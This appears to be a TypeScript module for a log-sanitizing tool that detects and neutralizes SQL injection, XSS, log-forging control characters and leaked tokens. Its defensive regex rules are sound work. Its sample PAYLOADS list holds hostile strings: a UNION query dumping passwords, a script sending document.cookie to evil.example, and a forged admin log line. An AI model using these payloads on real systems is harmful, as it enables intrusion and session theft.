/**
 * Client-side port of LogCleanse's SecuritySanitizer.
 *
 * Mirrors the CLI's behaviour:
 *   1. Bearer tokens (and other secrets) are always redacted.
 *   2. If any SQLi / XSS rule matches, the record is flagged as a threat and
 *      dangerous characters are neutralized:  '  ->  ''   <  ->  &lt;   >  ->  &gt;
 *   3. Control characters are escaped so a single record cannot forge new log
 *      lines or drive the terminal it is later printed to.
 */

export type RuleCategory = "sqli" | "xss" | "control" | "secret";

export interface Rule {
  id: string;
  category: RuleCategory;
  label: string;
  pattern: RegExp;
}

export interface Finding {
  rule: Rule;
  count: number;
}

export interface SanitizeResult {
  output: string;
  findings: Finding[];
  blocked: number;
  isThreat: boolean;
  elapsedMs: number;
}

export const RULES: Rule[] = [
  // SQL injection
  { id: "sqli.union", category: "sqli", label: "UNION-based SELECT", pattern: /\bUNION(\s+ALL)?\s+SELECT\b/gi },
  { id: "sqli.tautology", category: "sqli", label: "Boolean tautology", pattern: /'\s*OR\s+'?\w+'?\s*=\s*'?\w+/gi },
  { id: "sqli.comment", category: "sqli", label: "Comment truncation", pattern: /--|\/\*[\s\S]*?\*\//g },
  {
    id: "sqli.stacked",
    category: "sqli",
    label: "Stacked query",
    pattern: /;\s*(DROP|DELETE|INSERT|UPDATE|ALTER|TRUNCATE)\b/gi,
  },
  { id: "sqli.keyword", category: "sqli", label: "DML / DDL keyword", pattern: /\b(SELECT|INSERT|DELETE|UPDATE|DROP)\b/gi },
  {
    id: "sqli.timing",
    category: "sqli",
    label: "Time-based blind probe",
    pattern: /\b(SLEEP|BENCHMARK|PG_SLEEP|WAITFOR\s+DELAY)\s*\(/gi,
  },

  // Cross-site scripting
  { id: "xss.script", category: "xss", label: "Inline <script> block", pattern: /<script\b[^>]*>[\s\S]*?<\/script\s*>/gi },
  {
    id: "xss.handler",
    category: "xss",
    label: "DOM event handler",
    pattern: /\bon(load|error|click|mouseover|focus|toggle)\s*=/gi,
  },
  { id: "xss.uri", category: "xss", label: "javascript: URI", pattern: /javascript\s*:/gi },
  { id: "xss.embed", category: "xss", label: "Embedded active element", pattern: /<(iframe|object|embed|svg)\b/gi },
  { id: "xss.data", category: "xss", label: "data:text/html URI", pattern: /data:text\/html/gi },

  // Control-character / log-forging
  { id: "ctrl.crlf", category: "control", label: "CR/LF log forging", pattern: /\r\n|\r|\n/g },
  { id: "ctrl.ansi", category: "control", label: "ANSI escape sequence", pattern: /\x1b\[[0-9;?]*[A-Za-z]/g },
  { id: "ctrl.c0", category: "control", label: "C0 control byte", pattern: /[\x00-\x08\x0b\x0c\x0e-\x1a\x1c-\x1f\x7f]/g },
  { id: "ctrl.bidi", category: "control", label: "Bidi override (Trojan Source)", pattern: /[‪-‮⁦-⁩]/g },

  // Secrets
  { id: "secret.bearer", category: "secret", label: "Bearer token", pattern: /bearer\s+[a-zA-Z0-9_\-.]{20,}/gi },
  { id: "secret.jwt", category: "secret", label: "Raw JWT", pattern: /\beyJ[\w-]{8,}\.[\w-]{8,}\.[\w-]{8,}/g },
  { id: "secret.aws", category: "secret", label: "AWS access key ID", pattern: /\bAKIA[0-9A-Z]{16}\b/g },
];

export const RULE_COUNT = RULES.length;

export const CATEGORY_LABEL: Record<RuleCategory, string> = {
  sqli: "SQLi",
  xss: "XSS",
  control: "CTRL",
  secret: "SECRET",
};

function rule(id: string): Rule {
  const found = RULES.find((r) => r.id === id);
  if (!found) throw new Error(`Unknown rule ${id}`);
  return found;
}

function countMatches(pattern: RegExp, text: string): number {
  pattern.lastIndex = 0;
  const matches = text.match(pattern);
  return matches ? matches.length : 0;
}

function hex(ch: string): string {
  return `\\x${ch.charCodeAt(0).toString(16).padStart(2, "0")}`;
}

function uni(ch: string): string {
  return `\\u${ch.charCodeAt(0).toString(16).padStart(4, "0")}`;
}

export function sanitize(raw: string): SanitizeResult {
  const start = typeof performance !== "undefined" ? performance.now() : Date.now();

  const findings: Finding[] = [];
  for (const r of RULES) {
    const count = countMatches(r.pattern, raw);
    if (count > 0) findings.push({ rule: r, count });
  }

  const isThreat = findings.some((f) => f.rule.category === "sqli" || f.rule.category === "xss");

  let text = raw;

  // 1. Secrets are redacted regardless of threat status.
  text = text.replace(rule("secret.bearer").pattern, "[REDACTED_TOKEN]");
  text = text.replace(rule("secret.jwt").pattern, "[REDACTED_JWT]");
  text = text.replace(rule("secret.aws").pattern, "[REDACTED_AWS_KEY]");

  // 2. Control characters: strip terminal escapes, make line breaks and raw bytes visible.
  text = text.replace(rule("ctrl.ansi").pattern, (m) => `[ANSI:${m.slice(1)}]`);
  text = text.replace(rule("ctrl.crlf").pattern, (m) => (m === "\r\n" ? "\\r\\n" : m === "\r" ? "\\r" : "\\n"));
  text = text.replace(rule("ctrl.c0").pattern, hex);
  text = text.replace(/\x1b/g, hex);
  text = text.replace(rule("ctrl.bidi").pattern, uni);

  // 3. Neutralize injection payloads exactly as the CLI does.
  if (isThreat) {
    text = text.replace(/'/g, "''").replace(/</g, "&lt;").replace(/>/g, "&gt;");
  }

  const end = typeof performance !== "undefined" ? performance.now() : Date.now();

  return {
    output: text,
    findings,
    blocked: findings.reduce((sum, f) => sum + f.count, 0),
    isThreat,
    elapsedMs: end - start,
  };
}

/** Render invisible control characters as Unicode control pictures for display. */
export function visualizeControl(text: string): string {
  return text.replace(/[\x00-\x1f\x7f‪-‮⁦-⁩]/g, (ch) => {
    const code = ch.charCodeAt(0);
    if (code === 0x0a) return "␊";
    if (code === 0x0d) return "␍";
    if (code === 0x1b) return "␛";
    if (code === 0x7f) return "␡";
    if (code < 0x20) return String.fromCharCode(0x2400 + code);
    return "␠";
  });
}

export interface Payload {
  id: string;
  label: string;
  value: string;
}

export const PAYLOADS: Payload[] = [
  {
    id: "sqli",
    label: "SQLi",
    value: "GET /api/users?id=1' OR '1'='1' UNION SELECT username, password FROM users-- HTTP/1.1",
  },
  {
    id: "xss",
    label: "XSS",
    value:
      "GET /search?q=<script>fetch('//evil.example/c?'+document.cookie)</script>&ref=<img src=x onerror=alert(1)> HTTP/1.1",
  },
  {
    id: "ctrl",
    label: "Control-Char Injection",
    value:
      "POST /login user=guest\r\n2026-11-26T10:42:01Z INFO auth success user=admin role=root\x1b[2K\x1b[1A\x00",
  },
  {
    id: "secret",
    label: "Token Leak",
    value:
      "GET /v1/billing Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiI0MiJ9.dBjftJeZ4CVPmB92K27uhbUJU1p1r_wW1gFWFOEjXk key=AKIAIOSFODNN7EXAMPLE",
  },
  {
    id: "clean",
    label: "Benign",
    value: "GET /api/v1/health 200 12.4ms ip=10.0.4.21 ua=curl/8.4.0",
  },
];
